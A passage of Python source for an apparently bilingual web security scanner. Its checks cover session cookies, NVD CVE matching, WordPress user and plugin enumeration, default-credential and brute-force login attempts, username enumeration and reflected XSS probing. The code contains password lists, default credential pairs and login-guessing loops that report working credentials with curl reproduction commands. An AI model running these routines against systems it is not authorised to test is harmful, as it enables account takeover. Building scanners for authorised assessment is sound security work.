              "random (~%d bits)." % (", Secure" if https else "", bits),
              "Le cookie de session semble bien protégé : HttpOnly, SameSite%s sont présents et le jeton est long et "
              "aléatoire (~%d bits)." % (", Secure" if https else "", bits)),
            "Flags OK; token length %d (~%d bits)." % (len(token), bits))

    bullets = "\n".join("• " + it for it in issues)
    return _result("present",
        L(lang,
          "The session cookie '" + name + "' has weaknesses:\n" + bullets,
          "Le cookie de session « " + name + " » présente des faiblesses :\n" + bullets),
        "Set-Cookie flags: HttpOnly=%s Secure=%s SameSite=%s · token %d chars (~%d bits)" % (
            "httponly" in low, "secure" in low, "samesite" in low, len(token), bits),
        **dict(G(lang, "session"), severity=worst))


# Map a detected technology name to its NVD vendor/product (CPE). Order matters:
# more specific names first.
_CPE_MAP = [
    ("apache http server", ("apache", "http_server")),
    ("apache tomcat", ("apache", "tomcat")),
    ("tomcat", ("apache", "tomcat")),
    ("apache", ("apache", "http_server")),
    ("nginx", ("nginx", "nginx")),
    ("openssl", ("openssl", "openssl")),
    ("php", ("php", "php")),
    ("wordpress", ("wordpress", "wordpress")),
    ("drupal", ("drupal", "drupal")),
    ("joomla", ("joomla", "joomla")),
    ("jquery ui", ("jquery", "jquery_ui")),
    ("jquery", ("jquery", "jquery")),
    ("bootstrap", ("getbootstrap", "bootstrap")),
    ("lodash", ("lodash", "lodash")),
    ("mariadb", ("mariadb", "mariadb")),
    ("mysql", ("oracle", "mysql")),
    ("microsoft-iis", ("microsoft", "internet_information_services")),
    ("iis", ("microsoft", "internet_information_services")),
    ("python", ("python", "python")),
    ("openssh", ("openbsd", "openssh")),
]


def _cpe_for(name):
    low = (name or "").lower()
    for key, cpe in _CPE_MAP:
        if key in low:
            return cpe
    return None


def cve_lookup_general(url, probe=None):
    """Cross-reference every disclosed software version against NVD and report the
    components with known vulnerabilities."""
    lang = (probe or {}).get("_lang", "en")
    techs = (probe or {}).get("techs") or []

    checked, hits, skipped, worst = [], [], [], 0.0
    for t in techs:
        name, version = (t.get("name") or ""), (t.get("version") or "")
        if not version:
            continue
        cpe = _cpe_for(name)
        if not cpe:
            skipped.append(name)
            continue
        checked.append("%s %s" % (name, version))
        res = _cve_lookup(cpe[0], cpe[1], version, limit=3)
        if res and res.get("top"):
            top = res["top"]
            worst = max(worst, max((it["score"] or 0) for it in top))
            lead = top[0]
            sc = ("CVSS %.1f" % lead["score"]) if lead["score"] is not None else "CVSS n/a"
            hits.append("• %s %s — %d known. Top: %s (%s)"
                        % (name, version, res.get("total", len(top)), lead["id"], sc))

    if not checked:
        return _result("inconclusive",
            L(lang,
              "No disclosed component could be matched to the vulnerability database" +
              (" (" + ", ".join(sorted(set(skipped))[:6]) + " not recognised)." if skipped else "."),
              "Aucun composant divulgué n'a pu être recoupé avec la base de vulnérabilités" +
              (" (" + ", ".join(sorted(set(skipped))[:6]) + " non reconnus)." if skipped else ".")))

    if hits:
        overall = _cvss_to_sev(worst) or "Medium"
        listing = "\n".join(hits)
        extra = (" Not matched: " + ", ".join(sorted(set(skipped))[:6]) + ".") if skipped else ""
        extra_fr = (" Non recoupés : " + ", ".join(sorted(set(skipped))[:6]) + ".") if skipped else ""
        return _result("present",
            L(lang,
              "Disclosed components with known vulnerabilities in NVD:\n" + listing + extra,
              "Composants divulgués avec des vulnérabilités connues dans NVD :\n" + listing + extra_fr),
            "Checked: " + ", ".join(checked),
            **dict(G(lang, "cve_general"), severity=overall))

    return _result("not_present",
        L(lang,
          "Checked " + ", ".join(checked) + " against NVD; no known vulnerabilities matched these exact versions.",
          "Vérifié " + ", ".join(checked) + " dans NVD ; aucune vulnérabilité connue ne correspond à ces versions exactes."),
        "Checked: " + ", ".join(checked))


# ---- WordPress-specific checks ----

def _wp_base(url, probe):
    base = (probe or {}).get("base") or url or ""
    return base.rstrip("/")


def wp_user_enum(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    base = _wp_base(url, probe)
    users = []
    seen = set()

    def add(name):
        name = (name or "").strip()
        if name and name.lower() not in seen:
            seen.add(name.lower())
            users.append(name)

    # 1) REST API — the quickest, if it is left open
    try:
        r = requests.get(base + "/wp-json/wp/v2/users", timeout=15, headers=_hdrs())
        if r.status_code == 200 and "application/json" in r.headers.get("content-type", ""):
            for u in (json.loads(r.text) or []):
                if isinstance(u, dict):
                    add(u.get("slug") or u.get("name"))
    except (requests.RequestException, ValueError):
        pass

    # 2) Author archives — /?author=N redirects to /author/<login>/
    for n in range(1, 7):
        try:
            r = requests.get(base + "/?author=%d" % n, timeout=12, headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            continue
        m = re.search(r"/author/([^/]+)/", str(r.url)) or re.search(r"/author/([^/\"']+)", r.text or "")
        if m:
            add(m.group(1))

    if users:
        return _result("present",
            L(lang,
              "WordPress leaked these usernames: " + ", ".join(users[:20]) + ". These are real accounts an "
              "attacker can target on the login page.",
              "WordPress a divulgué ces noms d'utilisateur : " + ", ".join(users[:20]) + ". Ce sont de vrais "
              "comptes qu'un attaquant peut viser sur la page de connexion."),
            "Usernames found: " + ", ".join(users),
            **G(lang, "wp_users"))
    return _result("not_present",
        L(lang, "No usernames came back from the REST API or author archives, so enumeration looks blocked here.",
                "Ni l'API REST ni les archives d'auteur n'ont renvoyé de nom d'utilisateur : l'énumération semble bloquée ici."))


def wp_plugin_theme_enum(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    base = _wp_base(url, probe)
    try:
        home = requests.get(base + "/", timeout=15, headers=_hdrs())
        html = home.text or ""
    except requests.RequestException as exc:
        return _result("error", L(lang, "The page could not be fetched.", "La page n'a pas pu être récupérée."), str(exc))

    plugins = sorted(set(re.findall(r"/wp-content/plugins/([a-z0-9][a-z0-9_-]+)/", html, re.I)))
    themes = sorted(set(re.findall(r"/wp-content/themes/([a-z0-9][a-z0-9_-]+)/", html, re.I)))

    def version_of(kind, name):
        for fn in ("readme.txt", "README.txt"):
            try:
                r = requests.get(base + "/wp-content/%s/%s/%s" % (kind, name, fn), timeout=10, headers=_hdrs())
                if r.status_code == 200:
                    m = re.search(r"Stable tag:\s*([0-9][\w.\-]*)", r.text or "", re.I) or \
                        re.search(r"Version:\s*([0-9][\w.\-]*)", r.text or "", re.I)
                    if m:
                        return m.group(1)
            except requests.RequestException:
                pass
        return ""

    items = []
    for name in plugins[:15]:
        v = version_of("plugins", name)
        items.append("plugin:" + name + (" " + v if v else ""))
    for name in themes[:8]:
        v = version_of("themes", name)
        items.append("theme:" + name + (" " + v if v else ""))

    if items:
        return _result("present",
            L(lang,
              "Installed add-ons are visible: " + ", ".join(items[:20]) + ". Each name and version is a lead an "
              "attacker checks against known plugin/theme exploits.",
              "Les composants installés sont visibles : " + ", ".join(items[:20]) + ". Chaque nom et version est "
              "une piste qu'un attaquant recoupe avec les exploits connus d'extensions/thèmes."),
            "Found: " + "; ".join(items),
            **G(lang, "wp_plugins"))
    return _result("not_present",
        L(lang, "No plugin or theme paths were exposed in the homepage HTML.",
                "Aucun chemin d'extension ou de thème n'était exposé dans le HTML de la page d'accueil."))




def _ver_tuple(v):
    out = []
    for part in str(v).split("."):
        m = re.match(r"\d+", part)
        out.append(int(m.group()) if m else 0)
    return tuple(out) or (0,)


def _wp_latest_version(timeout=15):
    """Fetch the current stable WordPress version from wordpress.org."""
    try:
        r = requests.get("https://api.wordpress.org/core/version-check/1.7/",
                         timeout=timeout, headers={"User-Agent": UA})
        if r.status_code == 200:
            for o in (json.loads(r.text).get("offers") or []):
                if o.get("current"):
                    return o["current"]
    except (requests.RequestException, ValueError):
        pass
    return None


def wp_version_cve(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    base = _wp_base(url, probe)
    version = (probe or {}).get("version") or ""
    if not version:
        for path, rx in (("/readme.html", r"Version\s+([0-9][\d.]+)"),
                         ("/", r'content="WordPress\s+([0-9][\d.]+)"'),
                         ("/feed/", r"v=([0-9][\d.]+)")):
            try:
                r = requests.get(base + path, timeout=12, headers=_hdrs())
                m = re.search(rx, r.text or "", re.I)
                if m:
                    version = m.group(1)
                    break
            except requests.RequestException:
                pass
    if not version:
        return _result("inconclusive",
            L(lang, "The WordPress version is not disclosed, so it can't be matched to known issues from here.",
                    "La version de WordPress n'est pas divulguée, impossible de la recouper avec des failles connues ici."))

    # Compare against the real current WordPress version instead of guessing.
    latest = _wp_latest_version()
    up_to_date = bool(latest and _ver_tuple(version) >= _ver_tuple(latest))

    if up_to_date:
        return _result("present",
            L(lang,
              "WordPress " + version + " is the current version (latest is " + latest + "), so the core is up to date "
              "— no known core CVEs apply. The only minor point is that the version is on show; hiding it gives an "
              "attacker one less hint.",
              "WordPress " + version + " est la version actuelle (la dernière est " + latest + "), le cœur est donc à "
              "jour — aucune CVE connue du cœur ne s'applique. Le seul point mineur : la version est affichée ; la "
              "masquer retire un indice à un attaquant."),
            "Version %s is current (latest %s)." % (version, latest),
            **dict(G(lang, "wp_version"), severity="Low"))

    cves = _cve_lookup("wordpress", "wordpress", version)
    behind_en = (" It is behind the current version (" + latest + ").") if latest else ""
    behind_fr = (" Elle est en retard sur la version actuelle (" + latest + ").") if latest else ""

    if cves is None:
        return _result("present",
            L(lang,
              "WordPress version " + version + " is publicly disclosed." + behind_en + " The CVE database could not be "
              "reached to list exact vulnerabilities — try again, or check WPScan / wpvulndb.",
              "La version " + version + " de WordPress est divulguée." + behind_fr + " La base CVE n'a pas pu être "
              "jointe pour lister les vulnérabilités exactes — réessayez, ou consultez WPScan / wpvulndb."),
            "Detected version: " + version + " (CVE lookup unavailable)",
            **G(lang, "wp_version"))

    top = cves.get("top", [])
    total = cves.get("total", 0)
    if not top:
        return _result("present",
            L(lang,
              "WordPress version " + version + " is disclosed." + behind_en + " No CVE in NVD matched this exact version.",
              "La version " + version + " de WordPress est divulguée." + behind_fr + " Aucune CVE de NVD ne correspond "
              "à cette version exacte."),
            "Detected version: " + version + " — 0 NVD matches",
            **G(lang, "wp_version"))

    overall = _cvss_to_sev(top[0]["score"]) or "Medium"
    lines = []
    for it in top:
        sc = ("CVSS %.1f" % it["score"]) if it["score"] is not None else "CVSS n/a"
        lines.append("%s (%s): %s" % (it["id"], sc, it["summary"]))
    listing = "\n".join(lines)

    return _result("present",
        L(lang,
          "WordPress " + version + " is out of date." + behind_en + " NVD lists %d known vulnerabilities referencing "
          "it. The most severe found:\n%s" % (total, listing),
          "WordPress " + version + " n'est pas à jour." + behind_fr + " NVD recense %d vulnérabilités connues qui la "
          "concernent. Les plus sévères trouvées :\n%s" % (total, listing)),
        "Version %s (latest %s) · %d NVD matches · top CVE: %s" % (version, latest or "?", total, top[0]["id"]),
        **dict(G(lang, "wp_version"), severity=overall))


_WP_PASSWORDS = ["admin", "password", "123456", "admin123", "wordpress", "letmein", "changeme"]


def wp_login_bruteforce(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    base = _wp_base(url, probe)
    login = base + "/wp-login.php"
    users = [u for u in ((probe or {}).get("users") or []) if u] or ["admin"]

    attempts, locked, success = 0, False, None
    for user in users[:3]:
        pw_list = _WP_PASSWORDS + [user, user + "123"]
        for pw in pw_list[:8]:
            s = requests.Session()
            s.cookies.set("wordpress_test_cookie", "WP Cookie check")
            data = {"log": user, "pwd": pw, "wp-submit": "Log In",
                    "redirect_to": base + "/wp-admin/", "testcookie": "1"}
            try:
                r = s.post(login, data=data, timeout=15, headers=_hdrs(), allow_redirects=False)
            except requests.RequestException:
                continue
            attempts += 1
            set_cookie = " ".join(v for k, v in r.headers.items() if k.lower() == "set-cookie")
            body = r.text or ""
            if "wordpress_logged_in" in set_cookie:
                success = (user, pw)
                break
            if re.search(r"too many|locked|rate limit|try again later|trop de tentatives|verrouill", body, re.I):
                locked = True
                break
        if success or locked:
            break

    if success:
        u, pw = success
        return _result("present",
            L(lang,
              "The login accepted real credentials: " + u + " / " + pw + ". The site can be taken over.",
              "La connexion a accepté de vrais identifiants : " + u + " / " + pw + ". Le site peut être pris en main."),
            "Working credentials: %s / %s (after %d attempts)" % (u, pw, attempts),
            reproduce=_repro(["curl", "-i", "--data",
                              "log=%s&pwd=%s&wp-submit=Log+In" % (u, pw), login]),
            **dict(G(lang, "wp_bruteforce"), severity="Critical"))
    if locked:
        return _result("not_present",
            L(lang,
              "The login started blocking repeated attempts, so brute force is rate-limited here.",
              "La connexion a commencé à bloquer les tentatives répétées : le brute force est limité ici."),
            "Lockout/rate-limit triggered after %d attempts." % attempts)
    return _result("present",
        L(lang,
          "The login took " + str(attempts) + " wrong passwords in a row without any lockout or rate limit. No "
          "credentials guessed from the short list, but nothing stops an attacker trying at machine speed.",
          "La connexion a encaissé " + str(attempts) + " mauvais mots de passe d'affilée sans aucun verrouillage ni "
          "limitation. Aucun identifiant deviné dans la courte liste, mais rien n'empêche un attaquant d'essayer à la "
          "vitesse d'une machine."),
        "%d attempts, no lockout, no weak default matched." % attempts,
        **dict(G(lang, "wp_bruteforce"), severity="Medium"))


# ---- default / weak credential check on a login form ----

USER_HINT = re.compile(r"user|login|email|name|uid|account", re.I)
PASS_HINT = re.compile(r"pass|pwd", re.I)
FAIL_HINT = re.compile(r"invalid|incorrect|failed|wrong|denied|try again|bad\s+user|"
                       r"not\s+found|unknown|error|authentication", re.I)

COMMON_PAIRS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("administrator", "administrator"), ("admin", "changeme"), ("admin", "1234"),
    ("root", "root"), ("root", "toor"), ("test", "test"),
    ("user", "user"), ("guest", "guest"),
]


def default_credentials(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page")
    if not action or not str(action).startswith("http"):
        return _result("error", L(lang, "No action URL for this form.",
                                   "Pas d'URL d'action pour ce formulaire."))
    method = (probe.get("method") or "get").lower()
    fields = probe.get("fields") or []

    pa = urlparse(action)
    base = urlunparse(pa._replace(query=""))
    # Keep every field present (routers like `page` and the submit button included),
    # so the form submits the way the app expects; only user/pass get swapped.
    base_data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
    for f in fields:
        base_data.setdefault(f, "1")

    user_field = next((f for f in fields if USER_HINT.search(f) and not PASS_HINT.search(f)), None)
    pass_field = next((f for f in fields if PASS_HINT.search(f)), None)
    if not user_field or not pass_field:
        return _result("inconclusive", L(lang, "Could not pick out the username and password fields on this form.",
                                         "Impossible d'identifier les champs nom d'utilisateur et mot de passe de ce formulaire."))

    def submit(user, pw):
        data = dict(base_data)
        data[user_field] = user
        data[pass_field] = pw
        try:
            if method == "post":
                return requests.post(base, data=data, timeout=15,
                                     headers=_hdrs(), allow_redirects=True)
            return requests.get(base, params=data, timeout=15,
                                headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            return None

    # Failure baseline: an account that is almost certainly wrong. Everything a real
    # default pair does is judged against how this known-bad login was answered.
    base_r = submit("prowl_nouser_" + uuid.uuid4().hex[:6], uuid.uuid4().hex[:10])
    if base_r is None:
        return _result("inconclusive", L(lang, "Could not reach the login form.",
                                         "Impossible de joindre le formulaire de connexion."))
    base_len = len(base_r.text)
    base_has_fail = bool(FAIL_HINT.search(base_r.text))

    hits, tried = [], []
    for user, pw in COMMON_PAIRS:
        r = submit(user, pw)
        if r is None:
            continue
        tried.append(f"{user}/{pw}")
        # A pair looks accepted when it stops answering like the known-bad login:
        # the failure wording disappears, the page size jumps, or it redirects away.
        differ = (
            (base_has_fail and not FAIL_HINT.search(r.text))
            or abs(len(r.text) - base_len) > max(80, base_len * 0.25)
            or _redirected_away(r, base)
        )
        if differ:
            hits.append(f"{user}/{pw}")

    excerpt = "Tried: " + ", ".join(tried) if tried else "No pair could be submitted."
    if hits:
        h = ", ".join(hits)
        return _result(
            "present",
            L(lang,
              "A default credential pair was accepted (the login answered differently from a "
              "known-bad attempt): " + h + ". Default or weak credentials are a direct way in.",
              "Un couple d'identifiants par défaut a été accepté (la connexion a répondu différemment d'une "
              "tentative sûrement fausse) : " + h + ". Des identifiants par défaut ou faibles sont une entrée directe."),
            excerpt + "\nAccepted / anomalous: " + h,
            **G(lang, "default_creds"),
        )
    return _result(
        "not_present",
        L(lang, "None of the common default credential pairs were accepted here.",
          "Aucun des couples d'identifiants par défaut courants n'a été accepté ici."),
        excerpt,
    )


# ---- username enumeration on a login form ----

def username_enumeration(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page")
    if not action or not str(action).startswith("http"):
        return _result("error", L(lang, "No action URL for this form.",
                                   "Pas d'URL d'action pour ce formulaire."))
    method = (probe.get("method") or "get").lower()
    fields = probe.get("fields") or []

    pa = urlparse(action)
    base = urlunparse(pa._replace(query=""))
    base_data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
    for f in fields:
        base_data.setdefault(f, "1")

    user_field = next((f for f in fields if USER_HINT.search(f) and not PASS_HINT.search(f)), None)
    pass_field = next((f for f in fields if PASS_HINT.search(f)), None)
    if not user_field:
        return _result("inconclusive", L(lang, "Could not pick out the username field on this form.",
                                         "Impossible d'identifier le champ nom d'utilisateur de ce formulaire."))

    wrong_pw = uuid.uuid4().hex[:12]

    def submit(user):
        data = dict(base_data)
        data[user_field] = user
        if pass_field:
            data[pass_field] = wrong_pw
        try:
            if method == "post":
                return requests.post(base, data=data, timeout=15,
                                     headers=_hdrs(), allow_redirects=True)
            return requests.get(base, params=data, timeout=15,
                                headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            return None

    # Baseline: a username that almost certainly does not exist. The password is wrong
    # for every attempt, so any difference in the answer is down to the username alone.
    fake_r = submit("prowl_nouser_" + uuid.uuid4().hex[:8])
    if fake_r is None:
        return _result("inconclusive", L(lang, "Could not reach the login form.",
                                         "Impossible de joindre le formulaire de connexion."))
    fake_len = len(fake_r.text)
    fake_fail = bool(FAIL_HINT.search(fake_r.text))

    candidates = ["admin", "administrator", "root", "user", "test", "guest"]
    differ = []
    for user in candidates:
        r = submit(user)
        if r is None:
            continue
        if ((fake_fail != bool(FAIL_HINT.search(r.text)))
                or abs(len(r.text) - fake_len) > max(60, fake_len * 0.2)
                or _redirected_away(r, base)):
            differ.append(user)

    if differ:
        d = ", ".join(differ)
        return _result(
            "present",
            L(lang,
              "The login answers differently for " + d + " than for a made-up username, so it reveals "
              "which accounts exist. An attacker can build a list of valid usernames before even trying passwords.",
              "La connexion répond différemment pour " + d + " que pour un nom inventé, donc elle révèle "
              "quels comptes existent. Un attaquant peut dresser une liste de noms valides avant même d'essayer des mots de passe."),
            "Usernames that produced a different response: " + d,
            **G(lang, "user_enum"),
        )
    return _result(
        "not_present",
        L(lang,
          "The login answered the same for real-looking and made-up usernames, so it does not appear to leak which accounts exist.",
          "La connexion a répondu pareil pour des noms vraisemblables et inventés, donc elle ne semble pas révéler quels comptes existent."),
        "Tested: " + ", ".join(candidates),
    )


# ---- password brute force on a login form ----

LOCKOUT_HINT = re.compile(r"too many|locked|lockout|blocked|rate.?limit|slow down|"
                          r"try again (?:later|in)|temporarily|captcha", re.I)

BRUTE_PASSWORDS = ["password", "123456", "admin", "admin123", "letmein", "welcome",
                   "qwerty", "password1", "12345678", "root", "changeme", "abc123"]


def brute_force(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page")
    if not action or not str(action).startswith("http"):
        return _result("error", L(lang, "No action URL for this form.",
                                   "Pas d'URL d'action pour ce formulaire."))
    method = (probe.get("method") or "get").lower()
    fields = probe.get("fields") or []

    pa = urlparse(action)
    base = urlunparse(pa._replace(query=""))
    base_data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
    for f in fields:
        base_data.setdefault(f, "1")

    user_field = next((f for f in fields if USER_HINT.search(f) and not PASS_HINT.search(f)), None)
    pass_field = next((f for f in fields if PASS_HINT.search(f)), None)
    if not user_field or not pass_field:
        return _result("inconclusive", L(lang, "Could not pick out the username and password fields on this form.",
                                         "Impossible d'identifier les champs nom d'utilisateur et mot de passe de ce formulaire."))

    username = "admin"

    def submit(pw):
        data = dict(base_data)
        data[user_field] = username
        data[pass_field] = pw
        try:
            if method == "post":
                return requests.post(base, data=data, timeout=15,
                                     headers=_hdrs(), allow_redirects=True)
            return requests.get(base, params=data, timeout=15,
                                headers=_hdrs(), allow_redirects=True)
        except requests.RequestException:
            return None

    # Baseline: one deliberately wrong password to compare each guess against.
    base_r = submit("prowl_wrong_" + uuid.uuid4().hex[:8])
    if base_r is None:
        return _result("inconclusive", L(lang, "Could not reach the login form.",
                                         "Impossible de joindre le formulaire de connexion."))
    base_len = len(base_r.text)
    base_fail = bool(FAIL_HINT.search(base_r.text))
    # Lockout wording already in the baseline page is just static content (security
    # hints, help text), not a real lockout, so it must not count as throttling.
    base_lockout = bool(LOCKOUT_HINT.search(base_r.text))

    attempts, cracked, throttled = 0, None, False
    for pw in BRUTE_PASSWORDS:
        r = submit(pw)
        attempts += 1
        if r is None:
            continue
        if r.status_code == 429 or (LOCKOUT_HINT.search(r.text) and not base_lockout):
            throttled = True
            break
        if ((base_fail and not FAIL_HINT.search(r.text))
                or abs(len(r.text) - base_len) > max(80, base_len * 0.25)
                or _redirected_away(r, base)):
            cracked = pw
            break

    if cracked:
        return _result(
            "present",
            L(lang,
              f"A password from a common list was accepted for '{username}': the account uses a weak, guessable password.",
              f"Un mot de passe d'une liste courante a été accepté pour « {username} » : le compte utilise un mot de passe faible et devinable."),
            f"Accepted: {username}/{cracked} after {attempts} attempt(s).",
            severity="High",
            impact=L(lang,
                     "An attacker can sign in as this account by guessing from a short list of common passwords.",
                     "Un attaquant peut se connecter avec ce compte en devinant depuis une courte liste de mots de passe courants."),
            fix=L(lang,
                  "Enforce strong, unique passwords, lock the account after a few failed attempts, and require multi-factor authentication.",
                  "Imposez des mots de passe forts et uniques, verrouillez le compte après quelques échecs, et exigez l'authentification multifacteur."),
        )
    if throttled:
        return _result(
            "not_present",
            L(lang,
              f"The login started blocking or rate-limiting after {attempts} failed attempt(s), so it has some brute-force protection.",
              f"La connexion a commencé à bloquer ou limiter le débit après {attempts} échec(s), elle a donc une certaine protection anti-brute-force."),
            f"Throttling or lockout detected on attempt {attempts}.",
        )
    return _result(
        "present",
        L(lang,
          f"The login accepted {attempts} wrong passwords in a row with no lockout or rate-limit. "
          "Nothing stops an attacker from guessing passwords at machine speed.",
          f"La connexion a accepté {attempts} mauvais mots de passe d'affilée sans verrouillage ni limitation de débit. "
          "Rien n'empêche un attaquant de deviner des mots de passe à la vitesse d'une machine."),
        f"{attempts} failed attempts for '{username}', no throttling or lockout observed.",
        **G(lang, "brute_force"),
    )


# ---- credential tests driven from an admin / login endpoint ----

_SESSION_NAME_RE = re.compile(r"(sess|sid|phpsessid|jsession|auth|token|login)", re.I)


def _probe_from_login_page(url, lang):
    """Fetch an admin/login URL, find its login form and turn it into a form
    probe (action, method, fields) the credential runners can use."""
    try:
        r = requests.get(url, timeout=15, headers=_hdrs(), allow_redirects=True)
    except requests.RequestException:
        return None
    g = _FormGrab()
    try:
        g.feed(r.text or "")
    except Exception:
        pass
    # Prefer the form that carries a password field; fall back to the usual pick.
    form = next((f for f in g.forms
                 if any(i.get("type") == "password" for i in f["inputs"])), None)
    if form is None:
        form = _pick_form(g.forms, url)
    if not form:
        return None
    act_url = urljoin(str(r.url), form["action"] or "")
    if not act_url.startswith("http"):
        act_url = str(r.url)
    return {
        "action": act_url,
        "method": form["method"],
        "fields": [i["name"] for i in form["inputs"] if i.get("name")],
        "_lang": lang,
    }


def admin_default_credentials(url, probe=None):
    """Exposed admin/login page: pull its form and try default credential pairs."""
    lang = (probe or {}).get("_lang", "en")
    lp = _probe_from_login_page((probe or {}).get("page") or url, lang)
    if lp is None:
        return _result("inconclusive",
            L(lang,
              "No login form could be read on this admin page, so credentials can't be tested here "
              "(it may need a session first, or the form loads with JavaScript).",
              "Aucun formulaire de connexion n'a pu être lu sur cette page d'administration, impossible d'y "
              "tester des identifiants (elle demande peut-être une session, ou le formulaire se charge en JavaScript)."))
    return default_credentials(url, lp)


def admin_brute_force(url, probe=None):
    """Exposed admin/login page: pull its form and probe for brute-force protection."""
    lang = (probe or {}).get("_lang", "en")
    lp = _probe_from_login_page((probe or {}).get("page") or url, lang)
    if lp is None:
        return _result("inconclusive",
            L(lang,
              "No login form could be read on this admin page, so brute-force protection can't be tested here.",
              "Aucun formulaire de connexion n'a pu être lu sur cette page d'administration, impossible d'y "
              "tester la protection contre la force brute."))
    return brute_force(url, lp)


def session_analysis(url, probe=None):
    """On a login form: find the session cookie the page issues and judge its
    protection flags and token strength (reuses the session-cookie evaluation)."""
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    target = probe.get("action") or probe.get("page") or url
    name = ""
    try:
        r = requests.get(target, timeout=15, headers=_hdrs(), allow_redirects=True)
        for raw in _set_cookie_lines(r):
            cn = raw.split("=", 1)[0].strip()
            if _SESSION_NAME_RE.search(cn):
                name = cn
                break
    except requests.RequestException as exc:
        return _result("error",
            L(lang, "The login page could not be loaded to inspect its session cookie.",
                    "La page de connexion n'a pas pu être chargée pour inspecter son cookie de session."),
            str(exc))
    if not name:
        return _result("inconclusive",
            L(lang,
              "This login page issues no session cookie before login, so there is nothing to analyse yet "
              "(the cookie may only be set once you are authenticated).",
              "Cette page de connexion ne pose aucun cookie de session avant l'authentification, il n'y a donc "
              "rien à analyser pour l'instant (le cookie n'est peut-être posé qu'une fois connecté)."))
    return session_check(url, {**probe, "target": target, "cookie_name": name, "_lang": lang})


# ---- field mapping on a form (pure observation) ----

def field_mapping(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    fields = probe.get("fields") or []
    if not fields:
        return _result("inconclusive", L(lang, "No fields were captured for this form.",
                                         "Aucun champ n'a été capturé pour ce formulaire."))
    method = (probe.get("method") or "get").upper()
    action = probe.get("action") or probe.get("page")

    inputs = [f for f in fields if not SUBMIT_HINT.search(f) and f.lower() != "page"]
    routers = [f for f in fields if f.lower() == "page"]
    buttons = [f for f in fields if SUBMIT_HINT.search(f)]

    lines = [f"Method: {method}"]
    if action:
        lines.append(f"Action: {action}")
    lines.append("Input fields worth testing: " + (", ".join(inputs) if inputs else "none"))
    if routers:
        lines.append("Routing field (kept in place, not injected): " + ", ".join(routers))
    if buttons:
        lines.append("Submit control: " + ", ".join(buttons))

    ins = ", ".join(inputs)
    summary = L(lang,
                f"This form submits by {method} with {len(inputs)} input field(s) worth testing"
                + (f": {ins}." if inputs else ".")
                + " The injection and XSS steps target these fields.",
                f"Ce formulaire s'envoie en {method} avec {len(inputs)} champ(s) de saisie à tester"
                + (f" : {ins}." if inputs else ".")
                + " Les étapes d'injection et de XSS visent ces champs.")
    return _result("info", summary, "\n".join(lines))


# ---- cross-site scripting on a form's fields ----

def form_xss(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    probe = probe or {}
    action = probe.get("action") or probe.get("page")
    if not action or not str(action).startswith("http"):
        return _result("error", L(lang, "No action URL for this form.",
                                   "Pas d'URL d'action pour ce formulaire."))
    method = (probe.get("method") or "get").lower()
    fields = probe.get("fields") or []

    pa = urlparse(action)
    base = urlunparse(pa._replace(query=""))
    base_data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
    for f in fields:
        base_data.setdefault(f, "1")

    # Test the real input fields, keeping the router (`page`) and submit button in place
    # so the form still submits the way the app expects.
    testable = [f for f in fields if not SUBMIT_HINT.search(f) and f.lower() != "page"]
    if not testable:
        testable = [f for f in fields if not SUBMIT_HINT.search(f)]
    if not testable:
        return _result("inconclusive", L(lang, "This form has no input field to test (only buttons).",
                                         "Ce formulaire n'a aucun champ de saisie à tester (que des boutons)."))

    token = "prowl" + uuid.uuid4().hex[:6]
    payload = f'"><{token}>'
    unencoded, encoded, hit_data = [], [], None
    for name in testable:
        data = dict(base_data)
        data[name] = payload
        try:
            if method == "post":
                r = requests.post(base, data=data, timeout=15, headers=_hdrs())
            else:
                r = requests.get(base, params=data, timeout=15, headers=_hdrs())
        except requests.RequestException:
            continue
        if f"<{token}>" in r.text:
            unencoded.append(name)
            if hit_data is None:
                hit_data = data
        elif f"&lt;{token}&gt;" in r.text or token in r.text:
            encoded.append(name)

    if unencoded:
        if method == "post":
            repro = _repro(["curl", "-X", "POST", base, "--data", urlencode(hit_data)])
        else:
            repro = _repro(["curl", base + "?" + urlencode(hit_data)])
        fields2 = ", ".join(unencoded)
        return _result(
            "present",
            L(lang,
              f"A script-like payload submitted in {fields2} comes back in the page with its tags intact. "
              "That is a strong sign of cross-site scripting: the form's input is not escaped on output.",
              f"Un payload de type script soumis dans {fields2} revient dans la page avec ses balises intactes. "
              "C'est un signe fort de cross-site scripting : l'entrée du formulaire n'est pas échappée à l'affichage."),
            f"Payload {payload} was reflected unencoded for: {fields2}.",
            reproduce=repro,
            explain=L(lang,
                      f"Prowl submitted the form with {payload} in the {fields2} field. "
                      "The `\"><...>` opens a new HTML tag; because it comes back as real tags, a browser would "
                      "run a script placed the same way.",
                      f"Prowl a soumis le formulaire avec {payload} dans le champ {fields2}. "
                      "Le `\"><...>` ouvre une nouvelle balise HTML ; comme il revient sous forme de vraies balises, "
                      "un navigateur exécuterait un script placé de la même façon."),
            **G(lang, "xss"),
        )
    if encoded:
        return _result(
            "not_present",
            L(lang,
              "The payload was reflected but safely encoded, so the form escapes its output here. XSS is unlikely through these fields.",
              "Le payload a été renvoyé mais encodé correctement, donc le formulaire échappe sa sortie ici. Un XSS par ces champs est peu probable."),
            f"Marker {token} appeared only in encoded form.",
        )
    return _result(
        "not_present",
        L(lang,
          "The payload was not reflected, so reflected XSS through this form's fields is unlikely here.",
          "Le payload n'a pas été renvoyé, donc un XSS réfléchi par les champs de ce formulaire est peu probable ici."),
